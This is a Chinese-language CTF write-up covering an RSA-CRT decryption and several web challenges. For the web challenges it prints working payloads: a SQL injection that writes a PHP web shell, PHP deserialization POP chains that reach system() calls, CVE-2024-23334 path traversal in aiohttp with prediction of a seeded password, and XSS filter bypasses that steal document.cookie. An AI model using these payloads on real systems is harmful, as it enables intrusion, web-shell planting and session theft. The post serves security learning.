p = 108043725609186781791705090463399988837848128384507136697546885182257613493145758848215714322999196482303958182639388180063206708575175264502030010971971799850889123915580518613554382722069874295016841596099030496486069157061211091761273568631799006187376088457421848367280401857536410610375012371577177832001
q = 121590551121540247114817509966135120751936084528211093275386628666641298457070126234836053337681325952068673362753408092990553364818851439157868686131416391201519794244659155411228907897025948436021990520853498462677797392855335364006924106615008646396883330251028071418465977013680888333091554558623089051503
dp = 11282958604593959665264348980446305500804623200078838572989469798546944577064705030092746827389207634235443944672230537015008113180165395276742807804632116181385860873677969229460704569172318227491268503039531329141563655811632035522134920788501646372986281785901019732756566066694831838769040155501078857473
dq = 46575357360806054039250786123714177813397065260787208532360436486982363496441528434309234218672688812437737096579970959403617066243685956461527617935564293219447837324227893212131933165188205281564552085623483305721400518031651417947568896538797580895484369480168587284879837144688420597737619751280559493857

# Solve and convert result to text
m = solve_rsa_crt(c, p, q, dp, dq)
flag = long_to_bytes(m)
print(f"Decrypted flag: {flag.decode()}")
```

## web

### sqlshell(复现)

没想到直接这么写orz

```bash
alice' union select 1,'<?php eval($_POST[1]);?>',3 INTO OUTFILE '/var/www/html/orange.php'#
```

```bash
1=system('cat /you_cannot_read_the_flag_directly');
```

### 臭皮吹泡泡(复现)

好长的pop链当时有其他比赛自己也没细看，跟着学学吧

```php
 <?php
error_reporting(0);
highlight_file(__FILE__);

class study
{
    public $study;

    public function __destruct()
    {
        if ($this->study == "happy") {
            echo ($this->study);
        }
    }
}
class ctf
{
    public $ctf;
    public function __tostring()
    {
        if ($this->ctf === "phpinfo") {
            die("u can't do this!!!!!!!");
        }
        ($this->ctf)(1);
        return "can can need";
    }
}
class let_me
{
    public $let_me;
    public $time;
    public function get_flag()
    {
        $runcode="<?php #".$this->let_me."?>";
        $tmpfile="code.php";
        try {
            file_put_contents($tmpfile,$runcode);
            echo ("we need more".$this->time);
            unlink($tmpfile);
        }catch (Exception $e){
            return "no!";
        }

    }
    public function __destruct(){
        echo "study ctf let me happy";
    }
}

class happy
{
    public $sign_in;

    public function __wakeup()
    {
        $str = "sign in ".$this->sign_in." here";
        return $str;
    }
}

$signin = $_GET['new_star[ctf'];
if ($signin) {
    $signin = base64_decode($signin);
    unserialize($signin);
}else{
    echo "你是真正的CTF New Star 吗？ 让我看看你的能力";
}
```

先讲一下野生wp的

```php
$exp=new happy;
$exp->sign_in=new ctf;
$expp = new let_me;
$expp->let_me = "\nsystem(\$_GET[1]);";
$expp->time = new study;
$exp->sign_in->ctf=array($expp,'get_flag');
echo serialize($exp);
```

最后肯定是需要进到`getflag()`写文件进去执行rce,最后的代码里由于有`.`可以被当成语句触发调用`__tostring()`,然后利用数组调用`($this->ctf)(1);`这里有换行是为了过滤前面的内容，提前闭合。至于调用study我不太明白，问的ai说的是保持链的生命周期。

原理是在unlink之前触发catch异常防止删掉`code.php`,懂博主在说什么实操不怎么顺利。

学一下官p的思路

官p的关键点是 `($this->ctf)(1);`这里的ctf可以赋值为sleep，这样可以先执行睡眠1s再删除文件

```php
$payload  = new happy();
$payload ->sign_in = new ctf();
$exp = new let_me();
$exp->let_me="?> <?php system('cat /flag');";
$exp->time=new ctf();
$exp->time->ctf="sleep";
$payload ->sign_in->ctf = array($exp,"get_flag");
echo base64_encode(serialize($payload));
```

由于类似于条件竞争，所以需要手速快一点或者用脚本。

### 臭皮的网站(复现)

源码给了提示

```markdown
YWlvaHR0cD8gbmdpbng/IHJlYWRmaWxlPw==
aiohttp? nginx? readfile?
```

网站是 aiohttp 框架，考察的是`CVE-2024-23334`

![57](./images/62.webp)

```python
HTTP/1.1 200 OK
Server: nginx/114.5.14
Content-Type: text/x-python
Etag: "17f68b1f9ac4ce00-fe6"
Last-Modified: Thu, 19 Sep 2024 04:34:35 GMT
Content-Length: 4070
Accept-Ranges: bytes
Date: Sun, 10 Nov 2024 13:10:38 GMT
Connection: close

import subprocess
from aiohttp import web
from aiohttp_session import setup as session_setup, get_session
from aiohttp_session.cookie_storage import EncryptedCookieStorage
import os
import uuid
import secrets
import random
import string
import base64
random.seed(uuid.getnode())
# pip install -i https://pypi.tuna.tsinghua.edu.cn/simple aiohttp_session cryptography
# pip install -i https://pypi.tuna.tsinghua.edu.cn/simple aiohttp==3.9.1

adminname = "admin"

def CreteKey():
    key_bytes = secrets.token_bytes(32)
    key_str = base64.urlsafe_b64encode(key_bytes).decode('ascii')
    return key_str

def authenticate(username, password):
    if username == adminname and password ==''.join(random.choices(string.ascii_letters + string.digits, k=8)):
        return True
    else:
        return False

async def middleware(app, handler):
    async def middleware_handler(request):
        try:
            response = await handler(request)
            response.headers['Server'] = 'nginx/114.5.14'
            return response
        except web.HTTPNotFound:
            response = await handler_404(request)
            response.headers['Server'] = 'nginx/114.5.14'
            return response
        except Exception:
            response = await handler_500(request)
            response.headers['Server'] = 'nginx/114.5.14'
            return response

    return middleware_handler

async def handler_404(request):
    return web.FileResponse('./template/404.html', status=404)

async def handler_500(request):
    return web.FileResponse('./template/500.html', status=500)

async def index(request):
    return web.FileResponse('./template/index.html')

async def login(request):
    data = await request.post()
    username = data['username']
    password = data['password']
    if authenticate(username, password):
        session = await get_session(request)
        session['user'] = 'admin'
        response = web.HTTPFound('/home')
        response.session = session
        return response
    else:
        return web.Response(text="账号或密码错误哦", status=200)

async def home(request):
    session = await get_session(request)
    user = session.get('user')
    if user == 'admin':
        return web.FileResponse('./template/home.html')
    else:
        return web.HTTPFound('/')

async def upload(request):
    session = await get_session(request)
    user = session.get('user')
    if user == 'admin':
        reader = await request.multipart()
        file = await reader.next()
        if file:
            filename = './static/' + file.filename
            with open(filename,'wb') as f:
                while True:
                    chunk = await file.read_chunk()
                    if not chunk:
                        break
                    f.write(chunk)
            return web.HTTPFound("/list")
        else:
            response = web.HTTPFound('/home')
            return response
    else:
        return web.HTTPFound('/')

async def ListFile(request):
    session = await get_session(request)
    user = session.get('user')
    command = "ls ./static"
    if user == 'admin':
        result = subprocess.run(command, shell=True, check=True, text=True, capture_output=True)
        files_list = result.stdout
        return web.Response(text="static目录下存在文件\n"+files_list)
    else:
        return web.HTTPFound('/')

async def init_app():
    app = web.Application()
    app.router.add_static('/static/', './static', follow_symlinks=True)
    session_setup(app, EncryptedCookieStorage(secret_key=CreteKey()))
    app.middlewares.append(middleware)
    app.router.add_route('GET', '/', index)
    app.router.add_route('POST', '/', login)
    app.router.add_route('GET', '/home', home)
    app.router.add_route('POST', '/upload', upload)
    app.router.add_route('GET', '/list', ListFile)
    return app

web.run_app(init_app(), host='0.0.0.0', port=80)
```

这里 `admin` 密码使用了随机数，然而随机数的 `randseed` 设置如下，`random.seed(uuid.getnode())`.

这里种子是固定值，即 MAC 地址，可以通过文件读取获取这个种子。

```markdown
/static/../../sys/class/net/eth0/address
```

读取到mac地址

```markdown
c6:7a:dd:01:e8:13#c67add01e813
```

```python
import random
import string
random.seed(0xc67add01e813)
print(''.join(random.choices(string.ascii_letters + string.digits, k=8)))
#xPcTBtpn
```

得到密码就可以正常登入了

定位一下上传文件的代码，简单分析进行以下操作

![58](./images/63.webp)

![59](./images/64.webp)

最后直接用开始的目录穿越就可以得到flag了

![60](./images/65.webp)

### PangBai 过家家（5）(复现)

在`bot.ts`里有内容

```ts
await page.setCookie({
        name: 'FLAG',
        value: process.env['FLAG'] || 'flag{test_flag}',
        httpOnly: false,
        path: '/',
        domain: 'localhost:3000',
        sameSite: 'Strict'
    });
```

```js
<img src=# onerror=alert(1);//
```

可以绕过但是不出网

跟踪附件中的后端源码，`page.ts` 中的 `/box/:id` 路由，会渲染我们的输入

```ts
router.get('/box/:id', async (ctx, next) => {
    const letter = Memory.get(ctx.params['id'])
    await ctx.render('letter', <TmplProps>{
        page_title: 'PangBai 过家家 (5)',
        sub_title: '查看信件',
        id: ctx.params['id'],
        hint_text: HINT_LETTERS[Math.floor(Math.random() * HINT_LETTERS.length)],
        data: letter ? {
            title: safe_html(letter.title),
            content: safe_html(letter.content)
        } : { title: TITLE_EMPTY, content: CONTENT_EMPTY },
        error: letter ? null : '找不到该信件'
    })
})
```

但是输入的内容都经过了 `safe_html` 过滤

```ts
function safe_html(str: string) {
    return str
        .replace(/<.*>/igm, '')
        .replace(/<\.*>/igm, '')
        .replace(/<.*>.*<\/.*>/igm, '')
}
```

可见这只是一个正则替换，正则中各个标志的作用：

- `i` 标志：忽略大小写
- `g` 标志：全局匹配，找到所有符合条件的内容
- `m` 标志：多行匹配，每次匹配时按行进行匹配，而不是对整个字符串进行匹配

  由于 `m` 的存在，匹配开始为行首，匹配结束为行尾，因此我们只需要把 `<` 和 `>` 放在不同行即可

```js
<script
>
fetch('/api/send', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({'title': "Cookie", 'content': document.cookie})
})
</script
>
```

还看的一种野生的方法，记录一下

```js
<img src=# onerror=fetch("/api/send",{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({"title":"123123123","content":document.cookie})});//
```

大体是一致的思路，只是为了绕过xss的限制

### ez_redis(复现)

这题考察是cve，直接扔链接了，好累

[vulhub/redis/CVE-2022-0543/README.zh-cn.md at master · vulhub/vulhub (github.com)](https://github.com/vulhub/vulhub/blob/master/redis/CVE-2022-0543/README.zh-cn.md)
